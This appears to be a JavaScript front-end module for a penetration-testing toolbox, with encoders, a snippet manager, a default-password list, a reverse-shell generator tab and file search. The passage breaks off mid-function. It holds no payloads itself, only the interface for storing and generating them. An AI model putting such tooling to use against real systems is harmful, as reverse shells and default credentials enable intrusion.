/* Quick tools: codec, snippets, default passwords, reverse shell, file search,
   translation, usage log. Loaded before app.js; app.js injects UI helpers. */
(function () {
  'use strict';

  let B = null;
  const Q = {
    tab: 'codec',
    codec: { mode: 'b64enc', input: '', output: '', meta: '', seq: 0 },
    snippets: { loaded: false, loading: false, items: [], categories: [], q: '', cat: 'all', limit: 120 },
    passwords: { loaded: false, loading: false, items: [], categories: [], q: '', cat: 'all' },
    shell: { ip: '', port: '4444', type: 'bash', output: '' },
    files: { q: '', items: [], status: null, loading: false, seq: 0, poll: null },
    translate: { from: 'auto', to: 'zh-CN', input: '', output: '', meta: '', busy: false, detected: '' },
    usage: { items: [], kinds: [], kind: 'all', q: '', limit: 200, loading: false }
  };

  const TABS = [
    ['codec', '编码解码', 'code'],
    ['snippets', '命令片段', 'terminal'],
    ['passwords', '默认口令', 'key'],
    ['shell', '反弹 Shell', 'zap'],
    ['files', '文件搜索', 'fileSearch'],
    ['translate', '翻译', 'globe']
  ];

  const CODEC_MODES = [
    ['b64enc', 'Base64 编码'],
    ['b64dec', 'Base64 解码'],
    ['b64urlenc', 'Base64URL 编码'],
    ['b64urldec', 'Base64URL 解码'],
    ['b32enc', 'Base32 编码'],
    ['b32dec', 'Base32 解码'],
    ['b58enc', 'Base58 编码'],
    ['b58dec', 'Base58 解码'],
    ['urlenc', 'URL 编码'],
    ['urldec', 'URL 解码'],
    ['hexenc', 'Hex 编码'],
    ['hexdec', 'Hex 解码'],
    ['unicodeenc', 'Unicode 转义'],
    ['unicodedec', 'Unicode 还原'],
    ['htmlenc', 'HTML 实体编码'],
    ['htmldec', 'HTML 实体解码'],
    ['rot13', 'ROT13'],
    ['jwt', 'JWT 解析'],
    ['timestamp', '时间戳转换'],
    ['hash', 'Hash 计算'],
    ['extract', '文本提取 / CIDR 展开'],
    ['smart', '智能尝试解码']
  ];

  function state() { return B ? B.state() : null; }
  function esc(v) { return B ? B.esc(v) : String(v == null ? '' : v); }
  function escAttr(v) { return B ? B.escAttr(v) : esc(v); }
  function icon(name, cls) { return B ? B.icon(name, cls) : ''; }
  function toast(msg, type) { if (B) B.toast(msg, type); }
  function copy(text) { if (B) B.copy(text); }
  function modal(opts) { return B ? B.modal(opts) : null; }
  function closeModal(el) { if (B) B.closeModal(el); }

  /* ---------------- init / render ---------------- */
  function init(bridge) {
    B = bridge;
    const grid = document.getElementById('grid');
    if (grid) {
      grid.addEventListener('click', onGridClick);
      grid.addEventListener('input', onGridInput);
      grid.addEventListener('change', onGridChange);
      grid.addEventListener('keydown', onGridKeydown);
    }
  }

  function setTab(tab) {
    Q.tab = tab || 'codec';
    render(Q.tab);
  }

  function render(tab) {
    if (!B) return;
    Q.tab = tab || Q.tab;
    const grid = document.getElementById('grid');
    if (!grid) return;
    grid.className = 'grid quick-grid';
    grid.innerHTML =
      '<section class="quick-page">' +
        '<div class="quick-tabs" role="tablist">' +
          TABS.map(([id, label, ic]) =>
            '<button class="quick-tab' + (Q.tab === id ? ' active' : '') + '" data-quick-tab="' + id + '" type="button">' +
              icon(ic) + '<span>' + esc(label) + '</span></button>').join('') +
        '</div>' +
        '<div class="quick-panel" id="quick-panel">' + panelHtml(Q.tab) + '</div>' +
      '</section>';
    afterRender(Q.tab);
  }

  function panelHtml(tab) {
    if (tab === 'snippets') return snippetsHtml();
    if (tab === 'passwords') return passwordsHtml();
    if (tab === 'shell') return shellHtml();
    if (tab === 'files') return filesHtml();
    if (tab === 'translate') return translateHtml();
    return codecHtml();
  }

  function afterRender(tab) {
    if (tab === 'codec') {
      const input = document.getElementById('qc-input');
      if (input) input.value = Q.codec.input;
      codecRun();
    } else if (tab === 'snippets') {
      if (!Q.snippets.loaded) loadSnippets();
      renderSnippetList();
    } else if (tab === 'passwords') {
      if (!Q.passwords.loaded) loadPasswords();
      renderPasswordList();
    } else if (tab === 'shell') {
      renderShell();
    } else if (tab === 'files') {
      loadFileStatus();
      renderFileResults();
    } else if (tab === 'translate') {
      renderTranslate();
    }
  }

  /* ---------------- codec ---------------- */
  function codecHtml() {
    return '<div class="codec-grid">' +
      '<div class="codec-box">' +
        '<div class="quick-row">' +
          '<select id="qc-mode" class="quick-select" aria-label="编码方式">' +
            CODEC_MODES.map(([id, label]) => '<option value="' + id + '"' + (Q.codec.mode === id ? ' selected' : '') + '>' + esc(label) + '</option>').join('') +
          '</select>' +
          '<button class="ghost-btn small" data-quick-act="codec-swap" type="button">' + icon('swap') + '交换</button>' +
          '<button class="ghost-btn small" data-quick-act="codec-clear" type="button">清空</button>' +
        '</div>' +
        '<textarea id="qc-input" class="quick-textarea" spellcheck="false" placeholder="输入要编码/解码的文本；也支持直接粘贴 JWT、时间戳或 Hash 原文"></textarea>' +
      '</div>' +
      '<div class="codec-box">' +
        '<div class="quick-row"><span class="quick-meta" id="qc-meta">' + esc(Q.codec.meta || '') + '</span>' +
          '<button class="primary-btn small" data-quick-act="codec-copy" type="button">' + icon('copy') + '复制结果</button></div>' +
        '<textarea id="qc-output" class="quick-textarea mono" readonly spellcheck="false" placeholder="结果会显示在这里"></textarea>' +
      '</div>' +
    '</div>' +
    '<p class="hint quick-hint">“智能尝试解码”会依次尝试 Base64、URL、Hex、Unicode、HTML 实体，并列出可读结果；“文本提取 / CIDR 展开”可提取 IPv4、URL、域名、C 段并展开小型网段。Hash 计算通过本机后端完成，文本不会离开本机。</p>';
  }

  function utf8ToB64(text) {
    const bytes = new TextEncoder().encode(text);
    let bin = '';
    for (let i = 0; i < bytes.length; i += 1) bin += String.fromCharCode(bytes[i]);
    return btoa(bin);
  }

  function b64ToUtf8(text) {
    const clean = String(text || '').replace(/\s+/g, '');
    const bin = atob(clean);
    const bytes = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i += 1) bytes[i] = bin.charCodeAt(i);
    return new TextDecoder('utf-8', { fatal: false }).decode(bytes);
  }

  function toBase64Url(text) {
    return utf8ToB64(text).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
  }

  function fromBase64Url(text) {
    let s = String(text || '').replace(/-/g, '+').replace(/_/g, '/');
    s += '='.repeat((4 - (s.length % 4)) % 4);
    return b64ToUtf8(s);
  }

  const B32 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
  const B58 = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';

  function base32Encode(text) {
    const bytes = new TextEncoder().encode(text);
    let bits = 0;
    let value = 0;
    let out = '';
    for (let i = 0; i < bytes.length; i += 1) {
      value = (value << 8) | bytes[i];
      bits += 8;
      while (bits >= 5) {
        out += B32[(value >>> (bits - 5)) & 31];
        bits -= 5;
      }
    }
    if (bits > 0) out += B32[(value << (5 - bits)) & 31];
    while (out.length % 8) out += '=';
    return out;
  }

  function base32Decode(text) {
    const clean = String(text || '').toUpperCase().replace(/[\s=\-]/g, '');
    let bits = 0;
    let value = 0;
    const bytes = [];
    for (const ch of clean) {
      const idx = B32.indexOf(ch);
      if (idx < 0) throw new Error('Base32 字符无效：' + ch);
      value = (value << 5) | idx;
      bits += 5;
      if (bits >= 8) {
        bytes.push((value >>> (bits - 8)) & 255);
        bits -= 8;
      }
    }
    return new TextDecoder('utf-8', { fatal: false }).decode(new Uint8Array(bytes));
  }

  function base58Encode(text) {
    const bytes = Array.from(new TextEncoder().encode(text));
    if (!bytes.length) return '';
    let zeros = 0;
    while (zeros < bytes.length && bytes[zeros] === 0) zeros += 1;
    if (zeros === bytes.length) return '1'.repeat(zeros);
    const digits = [0];
    for (let n = zeros; n < bytes.length; n += 1) {
      let carry = bytes[n];
      for (let i = 0; i < digits.length; i += 1) {
        carry += digits[i] << 8;
        digits[i] = carry % 58;
        carry = Math.floor(carry / 58);
      }
      while (carry) {
        digits.push(carry % 58);
        carry = Math.floor(carry / 58);
      }
    }
    let out = '1'.repeat(zeros);
    for (let i = digits.length - 1; i >= 0; i -= 1) out += B58[digits[i]];
    return out;
  }

  function base58Decode(text) {
    const s = String(text || '').trim();
    let zeros = 0;
    while (zeros < s.length && s[zeros] === '1') zeros += 1;
    const bytes = [];
    for (let n = zeros; n < s.length; n += 1) {
      const idx = B58.indexOf(s[n]);
      if (idx < 0) throw new Error('Base58 字符无效：' + s[n]);
      let carry = idx;
      for (let i = 0; i < bytes.length; i += 1) {
        carry += bytes[i] * 58;
        bytes[i] = carry & 255;
        carry >>= 8;
      }
      while (carry) {
        bytes.push(carry & 255);
        carry >>= 8;
      }
    }
    for (let i = 0; i < zeros; i += 1) bytes.push(0);
    bytes.reverse();
    return new TextDecoder('utf-8', { fatal: false }).decode(new Uint8Array(bytes));
  }

  function unique(list) {
    const seen = new Set();
    return list.filter((x) => {
      if (seen.has(x)) return false;
      seen.add(x);
      return true;
    });
  }

  function ipValid(ip) {
    const parts = String(ip || '').split('.');
    return parts.length === 4 && parts.every((p) => /^\d{1,3}$/.test(p) && Number(p) <= 255);
  }

  function ipToInt(ip) {
    return ip.split('.').reduce((n, p) => ((n << 8) >>> 0) + Number(p), 0) >>> 0;
  }

  function intToIp(n) {
    return [n >>> 24, (n >>> 16) & 255, (n >>> 8) & 255, n & 255].join('.');
  }

  function extractData(text) {
    const src = String(text || '');
    const ips = unique((src.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g) || []).filter(ipValid));
    const urls = unique((src.match(/https?:\/\/[^\s"'<>]+/g) || [])
      .map((u) => u.replace(/[),.;\]}]+$/, '')));
    const domains = unique((src.match(/\b(?:[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?\.)+[a-zA-Z]{2,24}\b/g) || [])
      .filter((d) => !ipValid(d)));
    const cidrs = unique((src.match(/\b(?:\d{1,3}\.){3}\d{1,3}\/\d{1,2}\b/g) || [])
      .filter((c) => {
        const [ip, prefix] = c.split('/');
        return ipValid(ip) && Number(prefix) >= 0 && Number(prefix) <= 32;
      }));
    const cSegs = unique(ips.map((ip) => ip.split('.').slice(0, 3).join('.') + '.0/24'));
    const expanded = [];
    const skipped = [];
    for (const cidr of cidrs) {
      const [ip, prefixText] = cidr.split('/');
      const prefix = Number(prefixText);
      const size = 2 ** (32 - prefix);
      if (size > 256) {
        skipped.push(cidr + '（' + size + ' 个地址，未展开）');
        continue;
      }
      const mask = prefix === 0 ? 0 : ((0xFFFFFFFF << (32 - prefix)) >>> 0);
      const base = ipToInt(ip) & mask;
      for (let i = 0; i < size; i += 1) expanded.push(intToIp((base + i) >>> 0));
    }
    const sections = [];
    if (ips.length) sections.push('IPv4（' + ips.length + '）\n' + ips.join('\n'));
    if (urls.length) sections.push('URL（' + urls.length + '）\n' + urls.join('\n'));
    if (domains.length) sections.push('域名（' + domains.length + '）\n' + domains.join('\n'));
    if (cSegs.length) sections.push('C 段（' + cSegs.length + '）\n' + cSegs.join('\n'));
    if (cidrs.length) sections.push('CIDR（' + cidrs.length + '）\n' + cidrs.concat(skipped).join('\n'));
    const expandedUnique = unique(expanded);
    if (expandedUnique.length) {
      const shown = expandedUnique.slice(0, 2048);
      sections.push('CIDR 展开（' + expandedUnique.length + '）\n' + shown.join('\n') +
        (expandedUnique.length > shown.length ? '\n…（仅显示前 ' + shown.length + ' 个）' : ''));
    }
    return sections.length ? sections.join('\n\n') : '未提取到 IPv4 / URL / 域名 / CIDR';
  }

  function utf8ToHex(text) {
    return Array.from(new TextEncoder().encode(text)).map((b) => b.toString(16).padStart(2, '0')).join('');
  }

  function hexToUtf8(text) {
    const clean = String(text || '').replace(/0x/gi, '').replace(/[^0-9a-fA-F]/g, '');
    if (!clean.length) return '';
    if (clean.length % 2) throw new Error('Hex 长度不是偶数');
    const bytes = new Uint8Array(clean.length / 2);
    for (let i = 0; i < bytes.length; i += 1) bytes[i] = parseInt(clean.slice(i * 2, i * 2 + 2), 16);
    return new TextDecoder('utf-8', { fatal: false }).decode(bytes);
  }

  function unicodeEncode(text) {
    let out = '';
    for (const ch of String(text)) {
      const cp = ch.codePointAt(0);
      if (cp <= 0xFFFF) {
        out += '\\u' + cp.toString(16).padStart(4, '0');
      } else {
        const v = cp - 0x10000;
        out += '\\u' + Math.floor(v / 0x400 + 0xD800).toString(16) +
          '\\u' + (v % 0x400 + 0xDC00).toString(16);
      }
    }
    return out;
  }

  function unicodeDecode(text) {
    return String(text).replace(/\\u\{([0-9a-fA-F]{1,6})\}|\\u([0-9a-fA-F]{4})/g,
      (m, braced, plain) => String.fromCodePoint(parseInt(braced || plain, 16)));
  }

  function htmlEncode(text) {
    return String(text).replace(/[&<>"']/g, (c) => ({
      '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'
    }[c]));
  }

  function htmlDecode(text) {
    // DOMParser builds an inert document: entities are decoded without
    // executing scripts or loading resources from pasted HTML.
    const doc = new DOMParser().parseFromString(String(text), 'text/html');
    return doc.documentElement.textContent || '';
  }

  function rot13(text) {
    return String(text).replace(/[a-zA-Z]/g, (c) => {
      const base = c <= 'Z' ? 65 : 97;
      return String.fromCharCode((c.charCodeAt(0) - base + 13) % 26 + base);
    });
  }

  function formatTime(ms) {
    const d = new Date(ms);
    return '本地：' + d.toLocaleString() + '\nUTC：' + d.toISOString() + '\n秒：' + Math.floor(ms / 1000) + '\n毫秒：' + ms;
  }

  function timestampValue(text) {
    const s = String(text || '').trim();
    if (!s) return '';
    if (/^\d{10}$/.test(s)) return formatTime(Number(s) * 1000);
    if (/^\d{13}$/.test(s)) return formatTime(Number(s));
    const d = new Date(s);
    if (Number.isNaN(d.getTime())) throw new Error('无法识别时间戳或日期');
    return formatTime(d.getTime());
  }

  function jwtValue(text) {
    const parts = String(text || '').trim().split('.');
    if (parts.length < 2) throw new Error('JWT 至少需要 header.payload 两段');
    const header = JSON.parse(fromBase64Url(parts[0]));
    const payload = JSON.parse(fromBase64Url(parts[1]));
    const meta = [];
    if (payload.exp) meta.push('过期时间：' + new Date(payload.exp * 1000).toLocaleString());
    if (payload.iat) meta.push('签发时间：' + new Date(payload.iat * 1000).toLocaleString());
    if (payload.nbf) meta.push('生效时间：' + new Date(payload.nbf * 1000).toLocaleString());
    return 'Header\n' + JSON.stringify(header, null, 2) +
      '\n\nPayload\n' + JSON.stringify(payload, null, 2) +
      (meta.length ? '\n\n' + meta.join('\n') : '');
  }

  function safeDecode(label, fn, input) {
    try {
      const out = fn(input);
      if (!out || out === input) return null;
      return '【' + label + '】\n' + out;
    } catch (e) {
      return null;
    }
  }

  function smartDecode(text) {
    const input = String(text || '').trim();
    if (!input) return '';
    const results = [];
    const add = (r) => { if (r && results.indexOf(r) < 0) results.push(r); };
    add(safeDecode('Base64', b64ToUtf8, input));
    add(safeDecode('Base64URL', fromBase64Url, input));
    add(safeDecode('URL', decodeURIComponent, input));
    add(safeDecode('Hex', hexToUtf8, input));
    add(safeDecode('Unicode', unicodeDecode, input));
    add(safeDecode('HTML 实体', htmlDecode, input));
    if (input.split('.').length >= 2) add(safeDecode('JWT', jwtValue, input));
    return results.length ? results.join('\n\n') : '没有识别出可解码的内容';
  }

  function setCodecResult(text, meta) {
    Q.codec.output = String(text == null ? '' : text);
    Q.codec.meta = meta || '';
    const out = document.getElementById('qc-output');
    const mt = document.getElementById('qc-meta');
    if (out) out.value = Q.codec.output;
    if (mt) mt.textContent = Q.codec.meta;
  }

  let codecTimer = null;
  function codecRun() {
    const mode = Q.codec.mode;
    const input = Q.codec.input;
    // Invalidate any in-flight async hash before running the new mode; a late
    // hash response must not overwrite a subsequent Base64/URL/... result.
    const seq = ++Q.codec.seq;
    if (mode === 'hash') {
      if (!String(input).trim()) { setCodecResult('', 'MD5 / SHA1 / SHA256 / SHA512 / SHA3 / BLAKE2 / CRC32'); return; }
      const algos = ['md5', 'sha1', 'sha256', 'sha512', 'sha3_256', 'blake2b', 'crc32'];
      B.api.hashText(input, algos).then((res) => {
        if (seq !== Q.codec.seq) return;
        const h = res.hashes || {};
        const labels = [
          ['md5', 'MD5'], ['sha1', 'SHA1'], ['sha256', 'SHA256'], ['sha512', 'SHA512'],
          ['sha3_256', 'SHA3-256'], ['blake2b', 'BLAKE2b'], ['crc32', 'CRC32']
        ];
        setCodecResult(
          labels.map(([k, label]) => label + ': ' + (h[k] || '')).join('\n'),
          res.length + ' 字节 · 本机计算'
        );
      }).catch((e) => {
        if (seq === Q.codec.seq) setCodecResult('[错误] ' + e.message, '');
      });
      return;
    }
    try {
      let out = '';
      if (mode === 'b64enc') out = utf8ToB64(input);
      else if (mode === 'b64dec') out = b64ToUtf8(input);
      else if (mode === 'b64urlenc') out = toBase64Url(input);
      else if (mode === 'b64urldec') out = fromBase64Url(input);
      else if (mode === 'b32enc') out = base32Encode(input);
      else if (mode === 'b32dec') out = base32Decode(input);
      else if (mode === 'b58enc') out = base58Encode(input);
      else if (mode === 'b58dec') out = base58Decode(input);
      else if (mode === 'urlenc') out = encodeURIComponent(input);
      else if (mode === 'urldec') out = decodeURIComponent(input);
      else if (mode === 'hexenc') out = utf8ToHex(input);
      else if (mode === 'hexdec') out = hexToUtf8(input);
      else if (mode === 'unicodeenc') out = unicodeEncode(input);
      else if (mode === 'unicodedec') out = unicodeDecode(input);
      else if (mode === 'htmlenc') out = htmlEncode(input);
      else if (mode === 'htmldec') out = htmlDecode(input);
      else if (mode === 'rot13') out = rot13(input);
      else if (mode === 'jwt') out = jwtValue(input);
      else if (mode === 'timestamp') out = timestampValue(input);
      else if (mode === 'extract') out = extractData(input);
      else if (mode === 'smart') out = smartDecode(input);
      if (out.length > 200000) out = out.slice(0, 200000) + '\n…（结果过长，已截断）';
      setCodecResult(out, input ? (Array.from(new TextEncoder().encode(input)).length + ' 字节输入') : '');
    } catch (e) {
      setCodecResult('[错误] ' + e.message, '');
    }
  }

  function scheduleCodec() {
    clearTimeout(codecTimer);
    codecTimer = setTimeout(codecRun, 120);
  }

  function codecSwap() {
    const enc = /enc$/.test(Q.codec.mode);
    const dec = /dec$/.test(Q.codec.mode);
    if (enc) Q.codec.mode = Q.codec.mode.replace(/enc$/, 'dec');
    else if (dec) Q.codec.mode = Q.codec.mode.replace(/dec$/, 'enc');
    else if (Q.codec.mode === 'rot13') { /* symmetric */ }
    const old = Q.codec.input;
    Q.codec.input = Q.codec.output;
    Q.codec.output = old;
    render('codec');
  }

  /* ---------------- snippets ---------------- */
  function snippetsHtml() {
    const cats = ['all', 'fav'].concat(Q.snippets.categories || []);
    const labels = { all: '全部命令', fav: '收藏' };
    return '<div class="quick-toolbar">' +
        '<label class="quick-search">' + icon('search') +
          '<input id="qs-search" type="search" value="' + escAttr(Q.snippets.q) + '" placeholder="搜索命令、说明、标签（空格分隔多关键词）" autocomplete="off">' +
        '</label>' +
        '<button class="primary-btn small" data-quick-act="snip-add" type="button">' + icon('plus') + '添加片段</button>' +
        '<button class="ghost-btn small" data-quick-act="snip-import" type="button">导入</button>' +
        '<button class="ghost-btn small" data-quick-act="snip-export" type="button">导出</button>' +
        '<button class="ghost-btn small" data-quick-act="snip-seed" type="button">恢复内置</button>' +
      '</div>' +
      '<div class="chip-row" id="qs-cats">' +
        cats.map((c) => '<button class="chip' + (Q.snippets.cat === c ? ' active' : '') + '" data-quick-cat="' + escAttr(c) + '" type="button">' +
          esc(labels[c] || c) + '</button>').join('') +
      '</div>' +
      '<div class="quick-list-head"><span id="qs-count">' + (Q.snippets.loading ? '加载中…' : '') + '</span>' +
        '<span class="hint">点击命令即可复制；支持自定义增删改</span></div>' +
      '<div class="snippet-list" id="qs-list"></div>';
  }

  function snippetHay(item) {
    return [item.category, item.title, item.command, item.note, (item.tags || []).join(' ')]
      .join('\n').toLowerCase();
  }

  function filteredSnippets(q, limit) {
    const raw = String(q || '').trim().toLowerCase();
    const terms = raw ? raw.split(/\s+/).filter(Boolean) : [];
    const cat = Q.snippets.cat;
    const scored = [];
    for (const item of Q.snippets.items) {
      if (cat === 'fav' && !item.favorite) continue;
      if (cat !== 'all' && cat !== 'fav' && item.category !== cat) continue;
      const hay = snippetHay(item);
      if (terms.length && !terms.every((t) => hay.indexOf(t) >= 0)) continue;
      let score = 10;
      const title = String(item.title || '').toLowerCase();
      const cmd = String(item.command || '').toLowerCase();
      if (raw) {
        if (title === raw) score += 100;
        else if (title.indexOf(raw) >= 0) score += 50;
        if (cmd.indexOf(raw) >= 0) score += 30;
        if ((item.tags || []).join(' ').toLowerCase().indexOf(raw) >= 0) score += 20;
      }
      if (item.favorite) score += 8;
      score += Math.min(10, Number(item.usage_count) || 0);
      scored.push([score, item]);
    }
    scored.sort((a, b) => b[0] - a[0] || String(a[1].title).localeCompare(String(b[1].title), 'zh'));
    return scored.slice(0, limit || Q.snippets.limit).map((x) => x[1]);
  }

  function renderSnippetChips() {
    const el = document.getElementById('qs-cats');
    if (!el) return;
    const cats = ['all', 'fav'].concat(Q.snippets.categories || []);
    const labels = { all: '全部命令', fav: '收藏' };
    el.innerHTML = cats.map((c) => '<button class="chip' +
      (Q.snippets.cat === c ? ' active' : '') + '" data-quick-cat="' + escAttr(c) +
      '" type="button">' + esc(labels[c] || c) + '</button>').join('');
  }

  function snippetCard(item) {
    const tags = (item.tags || []).map((t) => '#' + t).join(' ');
    const source = item.source === 'builtin' ? '内置' : (item.source === 'tool' ? '来自工具' : '自定义');
    const used = item.last_used ? ' · 最近 ' + item.last_used.replace('T', ' ') : '';
    return '<article class="snippet-card" data-snippet-id="' + escAttr(item.id) + '">' +
      '<div class="snippet-head">' +
        '<span class="chip tiny">' + esc(item.category) + '</span>' +
        '<strong class="snippet-title">' + esc(item.title) + '</strong>' +
        '<span class="snippet-source">' + esc(source) + '</span>' +
        '<span class="spacer"></span>' +
        '<button class="icon-btn ' + (item.favorite ? 'active' : '') + '" data-quick-act="snip-fav" type="button" title="收藏">' + icon('star') + '</button>' +
        '<button class="icon-btn" data-quick-act="snip-edit" type="button" title="编辑">' + icon('edit') + '</button>' +
        '<button class="icon-btn" data-quick-act="snip-del" type="button" title="删除">' + icon('trash') + '</button>' +
      '</div>' +
      '<code class="snippet-cmd" data-quick-act="snip-copy" title="点击复制">' + esc(item.command) + '</code>' +
      (item.note ? '<p class="snippet-note">' + esc(item.note) + '</p>' : '') +
      '<div class="snippet-foot">' +
        '<span class="snippet-tags">' + esc(tags) + '</span>' +
        '<span class="hint">使用 ' + (Number(item.usage_count) || 0) + ' 次' + esc(used) + '</span>' +
        '<button class="primary-btn small" data-quick-act="snip-copy" type="button">' + icon('copy') + '复制</button>' +
      '</div>' +
    '</article>';
  }

  function renderSnippetList() {
    const list = document.getElementById('qs-list');
    const count = document.getElementById('qs-count');
    if (!list) return;
    if (Q.snippets.loading && !Q.snippets.loaded) {
      list.innerHTML = '<div class="quick-empty">正在加载命令片段…</div>';
      if (count) count.textContent = '';
      return;
    }
    const items = filteredSnippets(Q.snippets.q, Q.snippets.limit);
    const total = Q.snippets.items.length;
    if (count) {
      count.textContent = '显示 ' + items.length + ' / ' + total + ' 条' +
        (Q.snippets.q.trim() ? ' · 搜索“' + Q.snippets.q.trim() + '”' : '');
    }
    if (!items.length) {
      list.innerHTML = '<div class="quick-empty">' + icon('terminal') +
        '<div>没有匹配的命令片段。</div>' +
        '<div class="quick-empty-actions"><button class="ghost-btn small" data-quick-act="snip-add" type="button">添加一条</button></div></div>';
      return;
    }
    list.innerHTML = items.map(snippetCard).join('') +
      (filteredSnippets(Q.snippets.q, 9999).length > items.length
        ? '<button class="ghost-btn more-btn" data-quick-act="snip-more" type="button">显示更多</button>' : '');
  }

  async function loadSnippets(force) {
    if (Q.snippets.loading) {
      // A quick-page load may already be in flight; wait for it so callers
      // (the command palette) can render snippets when it finishes.
      for (let i = 0; i < 50 && Q.snippets.loading; i += 1) {
        await new Promise((r) => setTimeout(r, 60));
      }
      return;
    }
    if (Q.snippets.loaded && !force) return;
    Q.snippets.loading = true;
    renderSnippetList();
    try {
      const res = await B.api.snippets();
      Q.snippets.items = res.items || [];
      Q.snippets.categories = res.categories || [];
      Q.snippets.loaded = true;
    } catch (e) {
      toast('加载命令片段失败：' + e.message, 'error');
    } finally {
      Q.snippets.loading = false;
      if (Q.tab === 'snippets') {
        renderSnippetChips();
        renderSnippetList();
      }
      if (B.onSnippetsChanged) B.onSnippetsChanged();
    }
  }

  function snippetById(id) {
    return Q.snippets.items.find((i) => i.id === id) || null;
  }

  async function copySnippet(id) {
    const item = snippetById(id);
    if (!item) return;
    const ok = await B.copy(item.command);
    if (!ok) return;
    item.usage_count = (Number(item.usage_count) || 0) + 1;
    item.last_used = new Date().toISOString().slice(0, 19);
    renderSnippetList();
    B.api.useSnippet(id).catch(() => {});
  }

  function openSnippetEditor(item) {
    const editing = !!item;
    const t = item || { title: '', category: Q.snippets.categories[0] || '其他命令', command: '', note: '', tags: [], favorite: false };
    const overlay = modal({
      title: editing ? '编辑命令片段' : '添加命令片段',
      subtitle: '命令片段保存在 config\\snippets.json，可随时导出备份',
      size: 'medium',
      body: '<div class="form-grid">' +
          '<div class="field"><label>标题</label><input id="snip-title" value="' + escAttr(t.title) + '" placeholder="例如：SQL 注入布尔盲注"></div>' +
          '<div class="field"><label>分类</label><input id="snip-category" list="snip-cat-list" value="' + escAttr(t.category) + '">' +
            '<datalist id="snip-cat-list">' + (Q.snippets.categories || []).map((c) => '<option value="' + escAttr(c) + '"></option>').join('') + '</datalist></div>' +
        '</div>' +
        '<div class="field"><label>命令 / Payload</label><textarea id="snip-command" class="quick-textarea mono" rows="5" placeholder="要复制的命令">' + esc(t.command) + '</textarea></div>' +
        '<div class="field"><label>说明</label><textarea id="snip-note" class="quick-textarea" rows="2" placeholder="可选">' + esc(t.note || '') + '</textarea></div>' +
        '<div class="form-grid">' +
          '<div class="field"><label>标签（逗号分隔）</label><input id="snip-tags" value="' + escAttr((t.tags || []).join(',')) + '"></div>' +
          '<div class="field" style="justify-content:flex-end"><label class="check-row" style="margin:0"><input type="checkbox" id="snip-fav"' + (t.favorite ? ' checked' : '') + '><span>收藏</span></label></div>' +
        '</div>',
      footer: '<button class="ghost-btn" data-cancel type="button">取消</button>' +
        '<button class="primary-btn" data-save type="button">保存</button>',
      onMount(el) {
        const title = el.querySelector('#snip-title');
        const command = el.querySelector('#snip-command');
        const save = el.querySelector('[data-save]');
        el.querySelector('[data-cancel]').onclick = () => closeModal(el);
        save.onclick = async () => {
          const payload = Object.assign({}, t, {
            title: title.value.trim(),
            category: el.querySelector('#snip-category').value.trim() || '其他命令',
            command: command.value.trim(),
            note: el.querySelector('#snip-note').value.trim(),
            tags: el.querySelector('#snip-tags').value.split(',').map((x) => x.trim()).filter(Boolean),
            favorite: el.querySelector('#snip-fav').checked,
            id: t.id || '',
            source: t.source || 'user'
          });
          if (!payload.title || !payload.command) { toast('标题和命令不能为空', 'error'); return; }
          save.disabled = true;
          try {
            const res = await B.api.saveSnippet(payload);
            const idx = Q.snippets.items.findIndex((x) => x.id === res.item.id);
            if (idx >= 0) Q.snippets.items[idx] = res.item;
            else Q.snippets.items.unshift(res.item);
            Q.snippets.categories = res.categories || Q.snippets.categories;
            closeModal(el);
            render('snippets');
            if (B.onSnippetsChanged) B.onSnippetsChanged();
            toast('片段已保存', 'success');
          } catch (e) {
            toast(e.message, 'error');
          } finally {
            save.disabled = false;
          }
        };
        setTimeout(() => title.focus(), 30);
      }
    });
    return overlay;
  }

  /* ---------------- file search ---------------- */
  function filesHtml() {
    return '<div class="quick-toolbar">' +
        '<label class="quick-search">' + icon('search') +
          '<input id="qf-search" type="search" value="' + escAttr(Q.files.q) + '" placeholder="输入文件名或路径关键词（空格分隔多关键词）" autocomplete="off">' +
        '</label>' +
        '<select id="qf-backend" class="quick-select" title="搜索引擎">' +
          '<option value="everything">Everything（推荐）</option>' +
          '<option value="local">本地索引</option>' +
        '</select>' +
        '<select id="qf-scope" class="quick-select" title="本地索引范围">' +
          '<option value="common">常用目录</option>' +
          '<option value="all">全盘（所有固定磁盘）</option>' +
        '</select>' +
        '<button class="ghost-btn small" data-quick-act="file-roots" type="button">' + icon('folder') + '搜索目录</button>' +
        '<button class="ghost-btn small" data-quick-act="file-reindex" type="button">' + icon('refresh') + '重建索引</button>' +
        '<button class="ghost-btn small" data-quick-act="file-start-everything" id="qf-start-ev" type="button" hidden>启动 Everything</button>' +
      '</div>' +
      '<div class="quick-list-head"><span class="quick-meta" id="qf-status">正在读取索引…</span>' +
        '<span class="hint" id="qf-hint">默认索引桌面、下载、文档和工具箱 tools</span></div>' +
      '<div class="file-results" id="qf-results">' +
        '<div class="quick-empty">' + icon('fileSearch') +
          '<div>输入文件名或路径关键词开始搜索；结果可以直接打开或定位到资源管理器。</div></div></div>';
  }

  function fmtSize(n) {
    n = Number(n) || 0;
    if (n < 1024) return n + ' B';
    if (n < 1024 * 1024) return (n / 1024).toFixed(1) + ' KB';
    if (n < 1024 * 1024 * 1024) return (n / 1024 / 1024).toFixed(1) + ' MB';
    return (n / 1024 / 1024 / 1024).toFixed(2) + ' GB';
  }

  function fmtDate(sec) {
    if (!sec) return '';
    const d = new Date(Number(sec) * 1000);
    return d.toLocaleString();
  }

  function renderFileStatus() {
    const st = Q.files.status;
    const status = document.getElementById('qf-status');
    const hint = document.getElementById('qf-hint');
    const scope = document.getElementById('qf-scope');
    const backend = document.getElementById('qf-backend');
    const startEv = document.getElementById('qf-start-ev');
    const reindex = document.querySelector('[data-quick-act="file-reindex"]');
    const rootsBtn = document.querySelector('[data-quick-act="file-roots"]');
    if (!st) return;
    if (scope) {
      scope.value = st.scope || 'common';
      scope.hidden = st.backend === 'everything';
    }
    if (backend) backend.value = st.backend || 'local';
    if (startEv) startEv.hidden = !(st.preferred_backend === 'everything' && !st.everything_ready);
    if (reindex) reindex.hidden = st.backend === 'everything';
    if (rootsBtn) rootsBtn.hidden = st.backend === 'everything';
